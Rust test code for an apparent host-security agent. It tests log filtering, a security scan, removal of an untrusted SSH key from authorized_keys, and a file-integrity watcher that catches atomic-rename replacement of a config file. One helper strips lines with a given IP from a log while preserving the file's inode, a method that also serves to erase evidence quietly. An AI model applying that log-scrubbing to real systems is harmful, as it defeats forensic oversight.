            fs::metadata(&log_file).unwrap().ino()
        };
        let filtered =
            filter_log_removing_token(&fs::read_to_string(&log_file).unwrap(), "198.51.100.88");
        rewrite_file_preserving_inode(&log_file, filtered.as_bytes()).expect("rewrite");
        assert_eq!(
            fs::read_to_string(&log_file).unwrap(),
            "keep line 1\nkeep line 2\n"
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            let inode_after = fs::metadata(&log_file).unwrap().ino();
            assert_eq!(inode_before, inode_after);
        }

        // High-level HostLensEngine facade smoke test
        let cfg = HostLensConfig {
            data_dir: dir.path().join("data").display().to_string(),
            sandbox_dir: dir.path().join("sandbox").display().to_string(),
            fim_paths: Vec::new(),
            ..HostLensConfig::default()
        };
        let engine = HostLensEngine::from_config(cfg).expect("engine init");
        let snap = engine.collect_metrics();
        assert_eq!(snap.node_id, "local");
        let scan = engine.run_security_scan("manual");
        assert_eq!(scan.detectors.len(), 6);
        assert_eq!(scan.score, 100);
        let stress = engine.stress_test(1).expect("stress");
        assert!(stress.ok);
        assert_eq!(stress.duration_sec, Some(1));
    }

    #[test]
    fn kernel_thread_guard_and_atomic_ssh_key_cleanup() {
        // Kernel thread detection: empty /proc/<pid>/cmdline -> true; normal userspace -> false
        assert!(is_kernel_thread_cmdline(b""));
        assert!(!is_kernel_thread_cmdline(b"/usr/bin/sleep\x0060\x00"));

        // Atomic authorized_keys replacement leaves no temp files and preserves legitimate keys
        let dir = tempdir().expect("tempdir");
        let auth_keys = dir.path().join("authorized_keys");
        let rules = RuleEngine::from_builtin().expect("builtin rules");
        let initial = format!(
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAValidKey ops@prod\n\
             ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAFakeDemoKey {}\n",
            ["hostlens-demo-", "untrusted"].concat()
        );
        fs::write(&auth_keys, &initial).expect("write authorized_keys");

        let removed = clean_authorized_keys_file_atomic(&auth_keys, &rules).expect("atomic clean");
        assert_eq!(removed, 1);

        let after = fs::read_to_string(&auth_keys).expect("read cleaned keys");
        assert!(after.contains("ops@prod"));
        assert!(!after.contains("untrusted"));

        // Ensure no leftover temporary files exist in the same directory
        let entries: Vec<_> = fs::read_dir(dir.path())
            .expect("read_dir")
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        assert_eq!(entries, vec!["authorized_keys".to_string()]);
    }

    #[test]
    fn fim_watcher_detects_atomic_rename_replacement() {
        let dir = tempdir().expect("tempdir");
        let data_dir = dir.path().join("data");
        let sandbox_dir = dir.path().join("sandbox");

        let cfg = HostLensConfig {
            data_dir: data_dir.display().to_string(),
            sandbox_dir: sandbox_dir.display().to_string(),
            fim_paths: Vec::new(),
            ..HostLensConfig::default()
        };

        let baseline =
            init_fim_baseline(&cfg.data_dir, &cfg.sandbox_dir, &cfg.fim_paths).expect("init fim");
        let (tx, mut rx) = broadcast::channel(32);
        let active = Arc::new(AtomicBool::new(false));
        let targets = collect_fim_targets(&cfg.fim_paths, &cfg.sandbox_dir);
        let _handle = start_fim_watcher(
            "local".to_string(),
            &targets,
            &baseline,
            tx,
            Arc::clone(&active),
        )
        .expect("start watcher");
        assert!(active.load(Ordering::Relaxed));

        let conf_path = sandbox_conf_path(&cfg.sandbox_dir);
        let orig_hash = baseline[0].sha256.clone();

        std::thread::sleep(Duration::from_millis(80));

        // 1st atomic replacement (like vim / passwd / usermod writing temp file then rename)
        let tmp1 = sandbox_dir.join(".critical_app.conf.tmp1");
        fs::write(&tmp1, "allow_root_remote = true # atomic rename 1\n").expect("write tmp1");
        fs::rename(&tmp1, &conf_path).expect("atomic rename 1");
        let hash1 = sha256_file(&conf_path).expect("hash1");
        assert_ne!(hash1, orig_hash);

        let mut ev1 = None;
        for _ in 0..40 {
            if let Ok(ev) = rx.try_recv() {
                if ev.actual_hash.as_deref() == Some(hash1.as_str()) {
                    ev1 = Some(ev);
                    break;
                }
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        let ev1 = ev1.expect("FIM watcher must catch first atomic rename replacement");
        assert_eq!(ev1.severity, Severity::Critical);
        assert_eq!(ev1.actual_hash.as_deref(), Some(hash1.as_str()));

        // Wait past dedup window then perform a 2nd atomic replacement to confirm inode is not lost
        std::thread::sleep(Duration::from_millis(200));
        let tmp2 = sandbox_dir.join(".critical_app.conf.tmp2");
        fs::write(&tmp2, "allow_root_remote = true # atomic rename 2\n").expect("write tmp2");
        fs::rename(&tmp2, &conf_path).expect("atomic rename 2");
        let hash2 = sha256_file(&conf_path).expect("hash2");
        assert_ne!(hash2, hash1);

        let mut ev2 = None;
        for _ in 0..40 {
            if let Ok(ev) = rx.try_recv() {
                if ev.actual_hash.as_deref() == Some(hash2.as_str()) {
                    ev2 = Some(ev);
                    break;
                }
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        let ev2 = ev2.expect("FIM watcher must catch subsequent atomic rename replacements");
        assert_eq!(ev2.actual_hash.as_deref(), Some(hash2.as_str()));
    }
}
